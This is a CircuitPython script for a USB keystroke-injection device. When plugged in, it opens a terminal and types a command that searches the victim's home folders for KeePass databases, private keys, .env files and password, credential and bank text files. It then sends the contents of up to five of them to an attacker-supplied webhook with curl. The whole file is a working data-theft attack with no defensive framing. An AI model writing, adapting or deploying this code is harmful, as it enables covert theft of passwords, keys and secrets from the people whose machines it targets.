import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS

# Read webhook from config file
with open("config.env") as f:
    for line in f:
        if line.startswith("WEBHOOK_URL="):
            WEBHOOK = line.strip().split("=", 1)[1]

kbd = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(kbd)

def fast_write(text, delay=0):
    for char in text:
        layout.write(char)
        time.sleep(delay)

time.sleep(2)

# Open terminal
kbd.press(Keycode.CONTROL, Keycode.ALT, Keycode.T)
kbd.release_all()
time.sleep(1.5)

# Search sensitive files and exfiltrate via curl
tail = "curl -s -X POST -d \"content=$msg\" '" + WEBHOOK + "' &"

cmd = ("msg=$(find $HOME/Desktop $HOME/Documents $HOME/Downloads "
    "-type f "
    r"\( "
    "-name '*.kdbx' -o -name '*.key' -o -name '*.pem' -o -name '*.env' "
    "-o -name 'password*.txt' -o -name 'wachtwoord*.txt' "
    "-o -name 'credentials*.txt' -o -name 'login*.txt' "
    "-o -name 'account*.txt' -o -name 'bank*.txt' -o -name 'secret*.txt' "
    r"\) "
    "2>/dev/null | head -5 | while read f; do echo \"$f: $(cat $f)\"; done | cut -c1-1900); "
    + tail + "\n")

fast_write(cmd)
